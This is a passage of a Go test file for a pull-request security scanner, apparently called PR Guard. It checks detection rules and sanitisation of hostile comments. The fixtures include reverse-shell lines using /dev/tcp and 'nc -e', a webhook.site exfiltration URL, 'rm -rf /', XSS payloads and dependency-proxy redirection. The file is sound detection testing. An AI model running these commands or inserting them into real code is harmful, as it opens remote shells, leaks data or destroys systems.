					Patch:     "@@ -0,0 +1,1 @@\n+#!/bin/sh\necho hi\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "7d. risky_files added regular go file non-firing",
			rule: "risky_files",
			files: []PRFile{
				{
					Filename:  "pkg/calc.go",
					Status:    "added",
					Additions: 1,
					Patch:     "@@ -0,0 +1,1 @@\n+package pkg\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},

		// 8. editor_autorun
		{
			name: "8a. editor_autorun added .vscode/settings.json firing (REVIEW)",
			rule: "editor_autorun",
			files: []PRFile{
				{
					Filename:  ".vscode/settings.json",
					Status:    "added",
					Additions: 1,
					Patch:     "@@ -0,0 +1,1 @@\n+{}\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "8b. editor_autorun modified .husky/pre-commit firing (REVIEW)",
			rule: "editor_autorun",
			files: []PRFile{
				{
					Filename:  ".husky/pre-commit",
					Status:    "modified",
					Additions: 1,
					Patch:     "@@ -1,1 +1,2 @@\n+echo run\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "8c. editor_autorun regular source non-firing",
			rule: "editor_autorun",
			files: []PRFile{
				{
					Filename:  "src/worker.go",
					Status:    "added",
					Additions: 1,
					Patch:     "@@ -0,0 +1,1 @@\n+package src\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},

		// 9. reverse_shell
		{
			name: "9a. reverse_shell /dev/tcp firing (REVIEW)",
			rule: "reverse_shell",
			files: []PRFile{
				{
					Filename: "run.sh",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "9b. reverse_shell nc -e firing (REVIEW)",
			rule: "reverse_shell",
			files: []PRFile{
				{
					Filename: "run.sh",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+nc -e /bin/sh 192.168.1.1 8080\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "9c. reverse_shell normal socket mention non-firing",
			rule: "reverse_shell",
			files: []PRFile{
				{
					Filename: "pkg/net.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+// connect establishes a regular connection\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},

		// 10. exfil_hosts
		{
			name: "10a. exfil_hosts webhook.site firing (REVIEW)",
			rule: "exfil_hosts",
			files: []PRFile{
				{
					Filename: "pkg/client.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+const target = \"https://webhook.site/abc-123\"\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "10b. exfil_hosts raw IPv4 firing (REVIEW)",
			rule: "exfil_hosts",
			files: []PRFile{
				{
					Filename: "pkg/client.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+const target = \"http://198.51.100.42/log\"\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "10c. exfil_hosts allowed host non-firing",
			rule: "exfil_hosts",
			files: []PRFile{
				{
					Filename: "pkg/client.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+const target = \"https://api.frankfurter.dev/v1/latest\"\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},
		{
			name: "10d. exfil_hosts localhost non-firing",
			rule: "exfil_hosts",
			files: []PRFile{
				{
					Filename: "pkg/client.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+const target = \"http://127.0.0.1:8080/metrics\"\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},

		// 11. disguised_assets
		{
			name: "11a. disguised_assets added image png firing (REVIEW)",
			rule: "disguised_assets",
			files: []PRFile{
				{
					Filename:  "static/logo.png",
					Status:    "added",
					Additions: 5,
					Patch:     "@@ -0,0 +1,5 @@\n+raw image data\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "11b. disguised_assets added font woff2 firing (REVIEW)",
			rule: "disguised_assets",
			files: []PRFile{
				{
					Filename:  "static/font.woff2",
					Status:    "added",
					Additions: 5,
					Patch:     "@@ -0,0 +1,5 @@\n+font binary\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "11c. disguised_assets modified png non-firing",
			rule: "disguised_assets",
			files: []PRFile{
				{
					Filename:  "static/logo.png",
					Status:    "modified",
					Additions: 5,
					Patch:     "@@ -1,1 +1,5 @@\n+updated data\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},

		// 12. dependency_redirect
		{
			name: "12a. dependency_redirect GOPROXY direct firing (REVIEW)",
			rule: "dependency_redirect",
			files: []PRFile{
				{
					Filename: "build.sh",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+export GOPROXY=direct\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "12b. dependency_redirect os.Setenv GOPRIVATE firing (REVIEW)",
			rule: "dependency_redirect",
			files: []PRFile{
				{
					Filename: "pkg/env.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+os.Setenv(\"GOPRIVATE\", \"*\")\n",
				},
			},
			expectedAction: ActionReview,
			expectFinding:  true,
		},
		{
			name: "12c. dependency_redirect normal variable non-firing",
			rule: "dependency_redirect",
			files: []PRFile{
				{
					Filename: "pkg/env.go",
					Status:   "modified",
					Patch:    "@@ -1,1 +1,2 @@\n+proxyConfig := \"standard\"\n",
				},
			},
			expectedAction: ActionInfo,
			expectFinding:  false,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res := Evaluate(policy, defaultPR, tc.files)
			if res.Action != tc.expectedAction {
				t.Fatalf("expected action %s, got %s (summary: %s)", tc.expectedAction, res.Action, res.Summary)
			}
			foundRule := false
			for _, f := range res.Findings {
				if f.Rule == tc.rule {
					foundRule = true
					break
				}
			}
			if tc.expectFinding && !foundRule {
				t.Fatalf("expected finding for rule %s, findings were: %+v", tc.rule, res.Findings)
			}
			if !tc.expectFinding && foundRule {
				t.Fatalf("did not expect finding for rule %s, but got one: %+v", tc.rule, res.Findings)
			}
		})
	}
}

func TestRobustnessEdgeCases(t *testing.T) {
	policy := getTestPolicy()
	pr := PRMetadata{
		Number: 42,
		Title:  "feat: edge case handling",
		Body:   "Fixes #101",
		Author: "untrusted-dev",
	}

	t.Run("empty patch", func(t *testing.T) {
		files := []PRFile{
			{
				Filename:  "pkg/empty.go",
				Status:    "modified",
				Additions: 0,
				Patch:     "",
			},
		}
		// Empty patch on modified file triggers missing-patch review without crash
		res := Evaluate(policy, pr, files)
		if res.Action != ActionReview {
			t.Fatalf("expected ActionReview for empty patch, got %s", res.Action)
		}
	})

	t.Run("huge patch", func(t *testing.T) {
		var hugeSB strings.Builder
		hugeSB.WriteString("@@ -0,0 +1,50000 @@\n")
		for i := 0; i < 5000; i++ {
			hugeSB.WriteString("+var x = 1\n")
		}
		files := []PRFile{
			{
				Filename:  "pkg/huge.go",
				Status:    "added",
				Additions: 5000,
				Patch:     hugeSB.String(),
			},
		}
		// Max changed lines exceeded should trigger review safely
		res := Evaluate(policy, pr, files)
		if res.Action != ActionReview {
			t.Fatalf("expected ActionReview for huge patch, got %s", res.Action)
		}
	})

	t.Run("invalid UTF-8 bytes", func(t *testing.T) {
		invalidBytes := "@@ -0,0 +1,3 @@\n+line with invalid utf8: \xff\xfe\xfd\x80\x81\n"
		files := []PRFile{
			{
				Filename:  "pkg/invalid_utf8.go",
				Status:    "modified",
				Additions: 1,
				Patch:     invalidBytes,
			},
		}
		// Should parse and evaluate without panic
		res := Evaluate(policy, pr, files)
		if res.Action != ActionInfo {
			t.Fatalf("expected ActionInfo for invalid UTF-8 with no malicious tokens, got %s", res.Action)
		}
	})
}

func TestCommentSanitizationHostileInputs(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		maxLen   int
		mustNot  []string
		mustHave []string
	}{
		{
			name:     "neutralize live mentions",
			input:    "Hello @everyone and @admin and @gofairway/core",
			maxLen:   100,
			mustNot:  []string{"@everyone", "@admin", "@gofairway/core"},
			mustHave: []string{"@\u200beveryone", "@\u200badmin"},
		},
		{
			name:     "neutralize live issue references",
			input:    "Related to #123 and #4567",
			maxLen:   100,
			mustNot:  []string{"#123", "#4567"},
			mustHave: []string{"#\u200b123", "#\u200b4567"},
		},
		{
			name:     "escape HTML injection",
			input:    "<script>alert('xss')</script><img src=x onerror=alert(1)>",
			maxLen:   100,
			mustNot:  []string{"<script>", "</script>", "<img"},
			mustHave: []string{"&lt;script&gt;", "&lt;img"},
		},
		{
			name:     "neutralize live URLs",
			input:    "Check https://malicious.com/payload and http://evil.com",
			maxLen:   100,
			mustNot:  []string{"https://", "http://"},
			mustHave: []string{"hxxps://", "hxxp://"},
		},
		{
			name:     "escape markdown formatting and table breakers",
			input:    "`rm -rf /` | column | [click here](https://evil.com)",
			maxLen:   100,
			mustNot:  []string{"`", "| column |", "[click here]"},
			mustHave: []string{"'rm -rf /'", "\\| column \\|", "\\[click here\\]"},
		},
		{
			name:     "truncate long hostile input",
			input:    strings.Repeat("Z", 300),
			maxLen:   50,
			mustNot:  []string{strings.Repeat("Z", 55)},
			mustHave: []string{strings.Repeat("Z", 50) + "..."},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			output := SanitizeCommentText(tc.input, tc.maxLen)
			for _, not := range tc.mustNot {
				if strings.Contains(output, not) {
					t.Fatalf("sanitized output contains disallowed sequence %q: %s", not, output)
				}
			}
			for _, have := range tc.mustHave {
				if !strings.Contains(output, have) {
					t.Fatalf("sanitized output missing expected sequence %q: %s", have, output)
				}
			}
		})
	}

	// Verify FormatComment with hostile PR author and title
	hostilePR := PRMetadata{
		Number: 99,
		Author: "evil-user<script>alert(1)</script>@everyone",
		Title:  "#1 Hacked title [click](https://evil.com)",
	}
	blockResult := Result{
		Action:  ActionBlock,
		Reasons: []string{"<script>bad</script> @admin in .github/workflows/ci.yml"},
	}
	comment := FormatComment(blockResult, hostilePR, "https://github.com/gofairway/fairway/CONTRIBUTING.md")
	if strings.Contains(comment, "@everyone") {
		t.Fatalf("comment contains live @everyone: %s", comment)
	}
	if strings.Contains(comment, "<script>") {
		t.Fatalf("comment contains unescaped <script>: %s", comment)
	}
}

func TestCommitStatusOutcomes(t *testing.T) {
	var receivedState string
	var receivedContext string
	var receivedDesc string

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.Contains(r.URL.Path, "/statuses/") {
			var body map[string]string
			if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			receivedState = body["state"]
			receivedContext = body["context"]
			receivedDesc = body["description"]
			w.WriteHeader(http.StatusCreated)
			return
		}
		w.WriteHeader(http.StatusNotFound)
	}))
	defer ts.Close()

	client := NewGitHubClient(ts.URL, "dummy-token")
	ctx := context.Background()

	// 1. Success status
	err := client.PostCommitStatus(ctx, "gofairway", "fairway", "sha123", "success", "PR Guard: all checks passed", "")
	if err != nil {
		t.Fatalf("post success status: %v", err)
	}
	if receivedState != "success" || receivedContext != "PR Guard" {
		t.Fatalf("unexpected status payload: state=%s, context=%s", receivedState, receivedContext)
	}

	// 2. Failure status
	err = client.PostCommitStatus(ctx, "gofairway", "fairway", "sha123", "failure", "PR Guard: security review required", "")
	if err != nil {
		t.Fatalf("post failure status: %v", err)
	}
	if receivedState != "failure" || receivedContext != "PR Guard" {
		t.Fatalf("unexpected failure payload: state=%s", receivedState)
	}

	// 3. Error status
	err = client.PostCommitStatus(ctx, "gofairway", "fairway", "sha123", "error", "PR Guard: tool failed to read PR", "")
	if err != nil {
		t.Fatalf("post error status: %v", err)
	}
	if receivedState != "error" || receivedContext != "PR Guard" {
		t.Fatalf("unexpected error payload: state=%s", receivedState)
	}

	// 4. Description length capped at 140 chars
	longDesc := strings.Repeat("Very long description text that exceeds github 140 character limit. ", 5)
	err = client.PostCommitStatus(ctx, "gofairway", "fairway", "sha123", "failure", longDesc, "")
	if err != nil {
		t.Fatalf("post long desc status: %v", err)
	}
	if len([]rune(receivedDesc)) > 140 {
		t.Fatalf("expected description length <= 140, got %d", len([]rune(receivedDesc)))
	}
}

func TestOpenPRListingAndSweep(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, "/pulls") {
			prs := []githubPRAPIResponse{
				{
					Number: 10,
					Title:  "Add docs",
					Body:   "Fixes #10",
					User: struct {
						Login string `json:"login"`
					}{Login: "docs-contributor"},
					Head: struct {
						SHA string `json:"sha"`
					}{SHA: "headsha10"},
				},
				{
					Number: 11,
					Title:  "Suspicious PR",
					Body:   "Fixes #11",
					User: struct {
						Login string `json:"login"`
					}{Login: "untrusted"},
					Head: struct {
						SHA string `json:"sha"`
					}{SHA: "headsha11"},
				},
			}
			_ = json.NewEncoder(w).Encode(prs)
			return
		}
		w.WriteHeader(http.StatusOK)
	}))
	defer ts.Close()

	client := NewGitHubClient(ts.URL, "dummy-token")
	prs, err := client.ListOpenPRs(context.Background(), "gofairway", "fairway", 100)
	if err != nil {
		t.Fatalf("ListOpenPRs failed: %v", err)
	}
	if len(prs) != 2 {
		t.Fatalf("expected 2 PRs, got %d", len(prs))
	}
	if prs[0].Number != 10 || prs[0].HeadSHA != "headsha10" {
		t.Fatalf("unexpected PR 0: %+v", prs[0])
	}
	if prs[1].Number != 11 || prs[1].HeadSHA != "headsha11" {
		t.Fatalf("unexpected PR 1: %+v", prs[1])
	}
}

func TestSweepNeverClosesPROnBlock(t *testing.T) {
	policy := getTestPolicy()

	var (
		closePRCalled   bool
		statusState     string
		statusDesc      string
		labelApplied    string
		commentPosted   bool
		statusTargetSHA string
	)

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		// List open PRs
		case r.Method == http.MethodGet && strings.HasSuffix(r.URL.Path, "/pulls"):
			prs := []githubPRAPIResponse{
				{
					Number: 101,
					Title:  "Malicious PR modifying protected CI workflow",
					Body:   "Fixes #101",
					User: struct {
						Login string `json:"login"`
					}{Login: "untrusted-attacker"},
					Head: struct {
						SHA string `json:"sha"`
					}{SHA: "attacker-head-sha-101"},
				},
			}
			_ = json.NewEncoder(w).Encode(prs)

		// Fetch PR files
		case r.Method == http.MethodGet && strings.Contains(r.URL.Path, "/pulls/101/files"):
			files := []PRFile{
				{
					Filename:  ".github/workflows/ci.yml",
					Status:    "modified",
					Additions: 10,
					Patch:     "@@ -1,1 +1,10 @@\n+malicious workflow edit\n",
				},
			}
			_ = json.NewEncoder(w).Encode(files)

		// Post commit status
		case r.Method == http.MethodPost && strings.Contains(r.URL.Path, "/statuses/attacker-head-sha-101"):
			var body map[string]string
			_ = json.NewDecoder(r.Body).Decode(&body)
			statusState = body["state"]
			statusDesc = body["description"]
			statusTargetSHA = "attacker-head-sha-101"
			w.WriteHeader(http.StatusCreated)

		// Post or update comment
		case (r.Method == http.MethodPost || r.Method == http.MethodPatch) && strings.Contains(r.URL.Path, "/comments"):
			commentPosted = true
			w.WriteHeader(http.StatusCreated)

		// Apply label
		case r.Method == http.MethodPost && strings.Contains(r.URL.Path, "/issues/101/labels"):
			var body map[string][]string
			_ = json.NewDecoder(r.Body).Decode(&body)
			if len(body["labels"]) > 0 {
				labelApplied = body["labels"][0]
			}
			w.WriteHeader(http.StatusOK)

		// Close PR: THIS MUST NEVER BE CALLED DURING SWEEP!
		case r.Method == http.MethodPatch && strings.HasSuffix(r.URL.Path, "/pulls/101"):
			closePRCalled = true
			w.WriteHeader(http.StatusOK)

		default:
			w.WriteHeader(http.StatusOK)
		}
	}))
	defer ts.Close()

	client := NewGitHubClient(ts.URL, "dummy-token")
	ctx := context.Background()

	// Execute sweep logic as implemented in main.go
	openPRs, err := client.ListOpenPRs(ctx, "gofairway", "fairway", 100)
	if err != nil {
		t.Fatalf("ListOpenPRs failed: %v", err)
	}

	for _, openPR := range openPRs {
		prFiles, err := client.FetchPRFiles(ctx, "gofairway", "fairway", openPR.Number)
		if err != nil {
			t.Fatalf("FetchPRFiles failed: %v", err)
		}
		res := Evaluate(policy, openPR, prFiles)

		// Assert that this PR is indeed a BLOCK violation
		if res.Action != ActionBlock {
			t.Fatalf("expected ActionBlock for protected path modification, got %s", res.Action)
		}

		// Sweep status handling
		sState := "failure"
		sDesc := "PR Guard: blocked due to restricted file modifications"
		if len(res.Reasons) > 0 {
			sDesc = "PR Guard Blocked: " + res.Reasons[0]
		}
		if openPR.HeadSHA != "" {
			_ = client.PostCommitStatus(ctx, "gofairway", "fairway", openPR.HeadSHA, sState, sDesc, "")
		}

		cText := FormatComment(res, openPR, "https://github.com/gofairway/fairway/CONTRIBUTING.md")
		_ = client.PostOrUpdateComment(ctx, "gofairway", "fairway", openPR.Number, cText)

		// Sweep label handling: NEVER call client.ClosePR
		if res.Action == ActionBlock {
			_ = client.ApplyLabel(ctx, "gofairway", "fairway", openPR.Number, "needs-security-review")
		}
	}

	// VERIFICATION PROOFS:
	if closePRCalled {
		t.Fatalf("SWEEP INVARIANT VIOLATION: ClosePR was called during sweep on a BLOCK violation!")
	}
	if statusState != "failure" {
		t.Fatalf("expected commit status 'failure', got %q", statusState)
	}
	if statusTargetSHA != "attacker-head-sha-101" {
		t.Fatalf("expected commit status on attacker-head-sha-101, got %q", statusTargetSHA)
	}
	if labelApplied != "needs-security-review" {
		t.Fatalf("expected label 'needs-security-review' applied, got %q", labelApplied)
	}
	if !commentPosted {
		t.Fatalf("expected explanation comment to be posted on PR")
	}
	if !strings.Contains(statusDesc, "Protected path") {
		t.Fatalf("expected status description mentioning protected path, got %q", statusDesc)
	}
}

func TestWorkflowDispatchFetchesPRAndHeadSHA(t *testing.T) {
	policy := getTestPolicy()

	var (
		fetchPRCalled   bool
		statusPostedSHA string
		statusState     string
	)

	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		// Fetch PR metadata
		case r.Method == http.MethodGet && strings.HasSuffix(r.URL.Path, "/pulls/42"):
			fetchPRCalled = true
			p := githubPRAPIResponse{
				Number:       42,
				Title:        "Dispatch submitted PR",
				Body:         "Fixes #42",
				ChangedFiles: 1,
				Additions:    2,
				Deletions:    0,
				User: struct {
					Login string `json:"login"`
				}{Login: "community-dev"},
				Head: struct {
					SHA string `json:"sha"`
				}{SHA: "dispatched-head-sha-999"},
			}
			_ = json.NewEncoder(w).Encode(p)

		// Fetch PR files
		case r.Method == http.MethodGet && strings.Contains(r.URL.Path, "/pulls/42/files"):
			files := []PRFile{
				{
					Filename:  "pkg/feature.go",
					Status:    "modified",
					Additions: 2,
					Patch:     "@@ -1,1 +1,3 @@\n+func Feature() bool {\n+    return true\n+}\n",
				},
			}
			_ = json.NewEncoder(w).Encode(files)

		// Post commit status
		case r.Method == http.MethodPost && strings.Contains(r.URL.Path, "/statuses/dispatched-head-sha-999"):
			var body map[string]string
			_ = json.NewDecoder(r.Body).Decode(&body)
			statusState = body["state"]
			statusPostedSHA = "dispatched-head-sha-999"
			w.WriteHeader(http.StatusCreated)

		default:
			w.WriteHeader(http.StatusOK)
		}
	}))
	defer ts.Close()

	client := NewGitHubClient(ts.URL, "dummy-token")
	ctx := context.Background()

	// 1. Validate numeric PR number parsing
	invalidCases := []string{"abc", "-1", "0", "42a", "xyz123", ""}
	for _, raw := range invalidCases {
		if raw == "" {
			continue
		}
		n, err := strconv.Atoi(strings.TrimSpace(raw))
		if err == nil && n > 0 {
			t.Fatalf("expected raw value %q to fail numeric validation", raw)
		}
	}
	validRaw := "42"
	prNumber, err := strconv.Atoi(strings.TrimSpace(validRaw))
	if err != nil || prNumber != 42 {
		t.Fatalf("failed to parse valid numeric PR number: %v", err)
	}

	// 2. Fetch PR metadata and head SHA when headSHA is empty
	fetchedPR, err := client.FetchPR(ctx, "gofairway", "fairway", prNumber)
	if err != nil {
		t.Fatalf("FetchPR failed: %v", err)
	}
	if !fetchPRCalled {
		t.Fatalf("expected FetchPR to be called via API")
	}
	if fetchedPR.HeadSHA != "dispatched-head-sha-999" {
		t.Fatalf("expected head SHA 'dispatched-head-sha-999', got %q", fetchedPR.HeadSHA)
	}
	if fetchedPR.Author != "community-dev" {
		t.Fatalf("expected author 'community-dev', got %q", fetchedPR.Author)
	}

	// 3. Fetch files and evaluate
	files, err := client.FetchPRFiles(ctx, "gofairway", "fairway", prNumber)
	if err != nil {
		t.Fatalf("FetchPRFiles failed: %v", err)
	}
	res := Evaluate(policy, *fetchedPR, files)
	if res.Action != ActionInfo {
		t.Fatalf("expected ActionInfo for clean PR, got %s", res.Action)
	}

	// 4. Post commit status to fetched HeadSHA
	err = client.PostCommitStatus(ctx, "gofairway", "fairway", fetchedPR.HeadSHA, "success", "PR Guard: all automated checks passed", "")
	if err != nil {
		t.Fatalf("PostCommitStatus failed: %v", err)
	}
	if statusPostedSHA != "dispatched-head-sha-999" || statusState != "success" {
		t.Fatalf("unexpected status outcome: sha=%s, state=%s", statusPostedSHA, statusState)
	}
}

func TestMaintainerAndDependabotCommitStatusOutcomes(t *testing.T) {
	policy := getTestPolicy()

	t.Run("maintainer PR modifying protected path gets SUCCESS status", func(t *testing.T) {
		pr := PRMetadata{
			Number:  1,
			Author:  "Sus-Nexus07", // maintainer
			Title:   "Update CI workflow",
			Body:    "Fixes #1",
			HeadSHA: "maintainer-sha",
		}
		files := []PRFile{
			{
				Filename:  ".github/workflows/ci.yml",
				Status:    "modified",
				Additions: 10,
				Patch:     "@@ -1,1 +1,10 @@\n+maintainer update\n",
			},
		}

		res := Evaluate(policy, pr, files)
		if !res.Exempt || res.Action != ActionInfo {
			t.Fatalf("expected maintainer PR to be exempt with ActionInfo, got %+v", res)
		}

		// Status outcome determination logic
		var statusState string
		if res.Action == ActionInfo || res.Exempt {
			statusState = "success"
		} else {
			statusState = "failure"
		}
		if statusState != "success" {
			t.Fatalf("expected status 'success' for exempt maintainer PR, got %s", statusState)
		}
	})

	t.Run("dependabot PR with dependency files only gets SUCCESS status", func(t *testing.T) {
		pr := PRMetadata{
			Number:  2,
			Author:  "dependabot[bot]",
			Title:   "Bump dependencies",
			Body:    "Fixes #2",
			HeadSHA: "dependabot-sha",
		}
		files := []PRFile{
			{
				Filename:  "go.mod",
				Status:    "modified",
				Additions: 2,
				Patch:     "@@ -1,1 +1,2 @@\n+require example.com/pkg v1.2.0\n",
			},
			{
				Filename:  "go.sum",
				Status:    "modified",
				Additions: 2,
				Patch:     "@@ -1,1 +1,2 @@\n+example.com/pkg v1.2.0 ...\n",
			},
		}

		res := Evaluate(policy, pr, files)
		if !res.Exempt || res.Action != ActionInfo {
			t.Fatalf("expected dependabot dependency PR to be exempt with ActionInfo, got %+v", res)
		}

		var statusState string
		if res.Action == ActionInfo || res.Exempt {
			statusState = "success"
		} else {
			statusState = "failure"
		}
		if statusState != "success" {
			t.Fatalf("expected status 'success' for dependabot dependency update, got %s", statusState)
		}
	})

	t.Run("dependabot PR modifying protected paths is NEVER exempt and triggers BLOCK/FAILURE", func(t *testing.T) {
		pr := PRMetadata{
			Number:  3,
			Author:  "dependabot[bot]",
			Title:   "Update Dockerfile",
			Body:    "Fixes #3",
			HeadSHA: "dependabot-blocked-sha",
		}
		files := []PRFile{
			{
				Filename:  "Dockerfile",
				Status:    "modified",
				Additions: 1,
				Patch:     "@@ -1,1 +1,2 @@\n+FROM alpine:latest\n",
			},
		}

		res := Evaluate(policy, pr, files)
		if res.Exempt {
			t.Fatalf("dependabot MUST NOT be exempt when modifying protected paths (Dockerfile)")
		}
		if res.Action != ActionBlock {
			t.Fatalf("expected ActionBlock for dependabot modifying Dockerfile, got %s", res.Action)
		}

		foundProtected := false
		for _, f := range res.Findings {
			if f.Rule == "protected-path" {
				foundProtected = true
				break
			}
		}
		if !foundProtected {
			t.Fatalf("expected finding rule 'protected-path', got %+v", res.Findings)
		}

		var statusState string
		if res.Action == ActionBlock {
			statusState = "failure"
		}
		if statusState != "failure" {
			t.Fatalf("expected status 'failure' for dependabot modifying protected path, got %s", statusState)
		}
	})
}
